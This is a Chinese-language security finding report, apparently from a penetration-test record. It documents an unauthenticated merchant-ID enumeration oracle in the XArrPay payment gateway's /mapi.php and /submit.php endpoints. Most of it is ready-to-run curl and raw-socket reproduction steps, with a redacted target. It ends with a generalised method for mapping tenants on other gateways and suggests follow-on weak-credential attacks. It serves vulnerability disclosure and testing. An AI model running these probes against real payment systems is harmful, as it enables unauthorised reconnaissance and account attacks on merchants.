# XArrPay 易支付网关商户 ID 存在性 oracle（/mapi.php + /submit.php 双入口，pid 判断先于验签）

## 一句话
两个支付入口在**补齐全套参数后**都执行「先查商户、后验签」：
- `pid` 存在 → 越过商户查询、落到验签分支：`/mapi.php` 回 45B `{"code":0,"msg":"签名错误","trade_no":""}`；`/submit.php` 回 12B 纯文本 `签名错误`
- `pid` 不存在 → 在验签之前被拦，两入口均回 24B 纯文本 `没有找到商户信息`

两态同为 HTTP 200、同为 `text/plain`（/mapi.php 存在态为 JSON），**只能靠业务文案与体积区分**。不需要任何 KEY，零凭据即可按 pid 自增区间测绘全站商户号。

> 版本说明：旧版本条目断言 `/submit.php` 无此 oracle、只能作阴性对照。该结论已被 finding_id=3912 推翻：当时只补到 `name`，缺 `sign`/`sign_type`/`notify_url`/`return_url`/`money`/`sitename`，请求停在「必填sign」校验，存在与不存在 pid 响应逐字相同，属于**参数没走完导致的假阴性**。本条目为双入口合并版。

## 前置条件
- 目标 443 可达；零账号 / 零 Cookie / 零 Token / 零 Authorization。
- **必须 `--noproxy '*'` 直连**：该域名解析到腾讯 EdgeOne，经采集代理易 TLS 断连或响应改写，造成全阴性。
- 桌面 Chrome UA（空 UA 可能被边缘直接 403/挑战页）。
- 参数必须补齐到「验签分支之前」：缺任一必填项都会停在参数校验链上游，永远看不到 oracle。
- `/submit.php` 的 `sign=x&sign_type=MD5` 也要带上——这是与旧版阴性结论的分水岭。

## 入口 A：/mapi.php（finding_id=2269）

### 0) 参数校验链（先证明顺序）
```bash
B=https://<TARGET>/mapi.php
curl -sS --noproxy '*' "$B"                                             # {"code":502,"message":"必填商户ID"}       [64B]
curl -sS --noproxy '*' "$B?pid=10951"                                   # {"code":502,"message":"必填支付方式"}     [68B]
curl -sS --noproxy '*' "$B?pid=10951&type=alipay"                       # {"code":502,"message":"必填商户订单号"}   [71B]
curl -sS --noproxy '*' "$B?pid=10951&type=alipay&out_trade_no=T1"       # {"code":502,"message":"必填商品名称"}     [68B]
```
补到 `name` 之后，才进入「商户存在性 → 验签」阶段。**这就是为什么不需要 KEY。**

### 1) 两点二值
```bash
Q='type=alipay&out_trade_no=T1&notify_url=https%3A%2F%2Fx.com%2Fn&return_url=https%3A%2F%2Fx.com%2Fr&money=1.00&sitename=test&name=testprod'

curl -sS --noproxy '*' "$B?pid=10951&$Q"
# → HTTP 200  text/plain  45B  {"code":0,"msg":"签名错误","trade_no":""}

curl -sS --noproxy '*' "$B?pid=99999999&$Q"
# → HTTP 200  text/plain  24B  没有找到商户信息
```

### 2) 稳定性采样（12 点，串行 ≥1.2s）
```
存在   45B {"code":0,"msg":"签名错误","trade_no":""}  ：10950 10951 10952 10953 10960 10000 11000
不存在 24B 没有找到商户信息                          ：1 2 3 10 100 1000 99999999
```
连续区间 10950–10960 均存在 ⇒ 商户号为**自增密集分配**，可批量枚举。

## 入口 B：/submit.php（finding_id=3912，2026-11-13 实测新增）

### 0) 路由真实性：先排除 SPA 兜底与统一拦截层
```bash
curl -sS -k --noproxy '*' -A "$UA" --resolve <TARGET>:443:<IP> \
     -w '|%{http_code}|%{size_download}' "https://<TARGET>/submit.php"
# 200|59  {"code":502,"message":"必填pid","data":{},"redirect":""}
```
同为根路径的随机探测形状互不相同，证明 `/submit.php` 是真实注册的应用路由：
- 随机 `GET /` → 4718B HTML（SPA 兜底）
- 随机 `POST /` → 404 / 9B `Not Found`
- 随机 `/api` → 59B 应用层 404（体积与 submit 无参同为 59B，**必须看 body 内容**）

### 1) 参数链
无参只报 `必填pid`；把下面整套参数补齐后才进入商户查询：
`pid` + `type` + `out_trade_no` + `notify_url` + `return_url` + `money` + `sitename` + `name` + `sign` + `sign_type`

### 2) 两点差分（内容判据）
```bash
BASE='https://<TARGET>/submit.php?type=alipay&out_trade_no=zz<自造时间戳>&notify_url=http%3A%2F%2F127.0.0.1%2Fn&return_url=http%3A%2F%2F127.0.0.1%2Fr&money=0.01&sitename=t&name=tprod&sign=x&sign_type=MD5'

curl -sS -k --noproxy '*' -A "$UA" "$BASE&pid=99999999"
# → HTTP 200  text/plain; charset=utf-8  24B  没有找到商户信息

curl -sS -k --noproxy '*' -A "$UA" "$BASE&pid=10951"
# → HTTP 200  text/plain; charset=utf-8  12B  签名错误
```
两态状态码、Content-Type 完全相同，**唯一差异是业务文案与体积（24B vs 12B）**，因此是内容型 oracle，不是状态码型。

### 3) 稳定性采样
`pid=99999999 / pid=1 / pid=88888888` → 全部 200 / 24B /「没有找到商户信息」，sha 全等，排除单点偶发。

### 4) 裸 socket 独立复核（不经过 HTTP 客户端库与代理）
Python3 原始 socket + ssl，`--resolve` 同一 IP：
```
[submit 无参]      HTTP/1.1 200 | raw len=70 | {"code":502,"message":"必填pid","data":{},"redirect":""}
[submit 不存在pid] HTTP/1.1 200 | raw len=35 | 18  没有找到商户信息
[submit 存在pid]   HTTP/1.1 200 | raw len=22 | c   签名错误
[mapi   不存在pid] HTTP/1.1 200 | raw len=35 | 18  没有找到商户信息
[mapi   存在pid]   HTTP/1.1 200 | raw len=56 | 2d  {"code":0,"msg":"签名错误","trade_no":""}
```
（raw len 与 curl `size_download` 的差值 = HTTP chunked 分块头开销，业务体长度逐字一致。）

## 判据表（两入口合并）
| 入口 | 响应 | 含义 |
|---|---|---|
| /submit.php | 24B 纯文本 `没有找到商户信息` | pid 不存在（验签前被拦） |
| /submit.php | 12B 纯文本 `签名错误` | **pid 存在**（已过商户查询，卡在验签） |
| /mapi.php | 24B 纯文本 `没有找到商户信息` | pid 不存在 |
| /mapi.php | 45B `{"code":0,"msg":"签名错误","trade_no":""}` | **pid 存在** |
| 两入口 | `{"code":502,"message":"必填XXX"}`（59–71B） | 参数没补齐，还在校验链上游（/submit.php 缺 sign 时是「必填sign」60B） |
| 两入口 | 403 / HTML 挑战页 | 边缘拦截：换 UA / 确认是否走代理 |

## 证伪条件
- 某个确定不存在的 pid（如 99999999）返回「签名错误」；或真实 pid（如 10951）返回「没有找到商户信息」→ 该入口 oracle 不成立。
- 实测：`/mapi.php` 12 点、`/submit.php` 1 发存在 + 3 发不存在，全部符合预期。

## 影响与边界
- 泄露的只有「商户号是否存在」。未取得订单、密钥或商户后台数据，故 /submit.php 单点定 **low**，双入口合并条目按既有口径定 **medium**。
- 拿到清单后可对每个 pid 做定向尝试（pid 侧弱密钥、商户后台弱凭据）；本条目只交付「精确打击面」，不做全量遍历（避免对生产网关产生大量请求噪声）。

## 失败时的常见原因
1. **参数没补到 sign（旧版误判的根因）**：`/submit.php?pid=...&type=alipay&out_trade_no=...&name=...` 缺 `sign`/`sign_type`/`notify_url`/`return_url`/`money`/`sitename` → 恒定 `{"code":502,"message":"必填sign"}` 60B，存在与不存在 pid 逐字相同，误判「无 oracle」。必须把整套参数带上。
2. 走代理：响应被改写 / TLS 断连 → 全阴性。
3. 空 UA：被边缘 403，误判「接口不存在」。
4. 只看 HTTP 状态码：两态都是 200，必须看 body 体积（24 vs 12 / 24 vs 45）与文案。
5. 混淆两入口的存在态：`/mapi.php` 存在态是 45B JSON，`/submit.php` 存在态是 12B 纯文本「签名错误」；不存在态两者都是 24B 同一句话。
6. 把 `/api` 的 59B 应用层 404 与 `/submit.php` 无参的 59B 混淆——体积相同，必须比对 body。

## 通用化
任何「先查商户/租户、后验签」的支付网关都能套同一套五步：
① 用缺参报错把参数链完整走到底（尤其别停在 sign 之前）；
② 以真实 pid 与不存在 pid 做两点差分（文案 + 体积 + 状态码 + Content-Type）；
③ 连续区间采样证明分配规律与稳定性；
④ 同 host 随机路径探测（/、/api、随机 POST）排除 SPA 兜底与统一拦截层；
⑤ 换一个独立通道（裸 socket / 另一 HTTP 客户端）复核，避免客户端/代理引入假象。